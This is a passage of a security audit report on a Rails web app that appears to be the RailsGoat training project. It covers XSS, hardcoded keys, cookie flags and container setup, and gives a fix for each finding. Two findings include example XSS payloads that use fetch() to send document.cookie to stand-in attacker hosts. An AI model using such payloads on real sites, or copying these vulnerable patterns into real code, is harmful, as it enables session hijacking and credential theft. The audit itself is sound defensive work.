- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is user-supplied data (set at registration or via profile/account settings). Calling `html_safe` on it bypasses Rails' automatic ERB output escaping, so any HTML/JavaScript stored in the field is rendered raw into every page's header for that user. An attacker can register or update their account with a name such as `<img src=x onerror="fetch('https://attacker.example/?c='+document.cookie)">` and, whenever that user's session renders the header (or an admin/user views the page in flows where this header is shown), the script executes in the application's origin. Impact includes session cookie theft, CSRF-token exfiltration to perform authenticated actions, keylogging, and defacement. The fix is to remove `html_safe` and let ERB escape the value.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```js
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The fragment (`location.hash`) is fully attacker-controlled: it is never sent to the server, so no server-side escaping/Rails sanitization applies. The script takes everything after `#`, decodes it, and concatenates it directly into a string passed to `document.write`, which parses it as HTML. An attacker can craft a URL such as:

  `https://metacorp.example.com/sessions/new#lang=<img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">`

  and send it to a victim (e.g., via phishing email). When the victim opens the link, the injected JavaScript executes in the context of the application origin, allowing the attacker to steal the session cookie, perform actions as the victim, or inject a fake login form to phish credentials on the trusted login page. The decoded input can also break out of the surrounding `div` tag to inject arbitrary elements/attributes. The fix is to never write raw input into the DOM — e.g., use `textContent` for the value and a whitelist of allowed parameter names, or drop the client-side rendering entirely.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets (salt and IV) in source code
- **File**: `config/initializers/constants.rb`:2-4
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The access-token salt and the IV used for encryption are hardcoded as string literals in a Rails initializer and are committed to the repository. Anyone with access to the source code (repository contributors, leaked repository, CI logs, packaged artifacts) can recover these values. With `ACCESS_TOKEN_SALT` known, an attacker can compute the same derived token values (e.g., brute-force or forge access tokens that were generated from low-entropy inputs). With a fixed, hardcoded `RG_IV`, encryption that reuses this IV across messages becomes deterministic and vulnerable to pattern recovery and manipulation (e.g., for CBC, prefix/tampering attacks). Both secrets should be rotated and loaded at deploy time from a secret manager or encrypted environment configuration, and the IV must be generated randomly per encryption operation and stored alongside the ciphertext.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key) / CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
if Rails.env.production?
  # Specify env variable/location/etc. to retrieve key from
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: The application defines a static, hard-coded cryptographic key (`KEY`) that is committed to source control and shipped with the codebase. Anyone with access to the repository, a deployed non-production artifact, or the source bundle can recover this key. Any feature that uses `KEY` for encryption, signing, token generation, or message authentication (e.g., cookie signing, password reset tokens, encrypted payloads) becomes forgeable/decryptable by an attacker who obtains the key, breaking confidentiality and integrity guarantees in development, test, and staging environments. Keys must never be embedded in source; they should be injected at runtime via environment variables or a secrets manager (e.g., Rails encrypted credentials), and the committed key should be rotated and purged from git history.

## config/initializers/session_store.rb

### [MEDIUM] Session Cookie Without HttpOnly Flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, which instructs browsers to expose the `_railsgoat_session` cookie to client-side JavaScript via `document.cookie`. If any cross-site scripting (XSS) vulnerability exists elsewhere in the application (e.g., in a rendered view or user-supplied content), an attacker can inject a script that reads the session cookie and exfiltrates it, enabling full session hijacking — the attacker can then replay the cookie to impersonate the victim, including admin users. Because this is an application-level session cookie (the default Rails cookie store also carries session data such as user IDs), the `httponly` flag should be enabled (it is the secure default) to prevent JavaScript access.

## openshift-configs/Dockerfile

### [MEDIUM] Use of end-of-life base image ruby:2.6.5 with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6 reached end-of-life in March 2021, and the `ruby:2.6.5` Docker image bundles a long-outdated Debian release (Buster) whose OpenSSL, libssl, zlib, and other system libraries no longer receive security patches. Any CVEs published in the Ruby interpreter (e.g., CVE-2021-41817 start-of-regexp DoS, CVE-2022-28739 ReDoS/buffer overread, CVE-2023-36617) or in the underlying OS packages remain unpatched in this image. An attacker can exploit these known, publicly documented vulnerabilities against the application, and the image cannot be brought to a patched state without upgrading.

### [LOW] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM ruby:2.6.5
...
WORKDIR /myapp
ADD . /myapp
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`, so by default the container process (the Ruby application) runs as UID 0. The `chgrp -R 0` / `chmod -R g+rwX` preparation shows intent to support OpenShift's random-UID enforcement, but on any Docker/Kubernetes runtime that does not enforce a non-root security context (including local development and default Kubernetes `runAsUser: 0`), the application runs with full root privileges inside the container. A remote code execution or file-write vulnerability in the application then grants the attacker root in the container, simplifying container escape, tampering with the image filesystem, and reading any root-owned secrets mounted into the pod. Adding an explicit non-root `USER` (which the group-ownership changes already support) would remove this weakness.
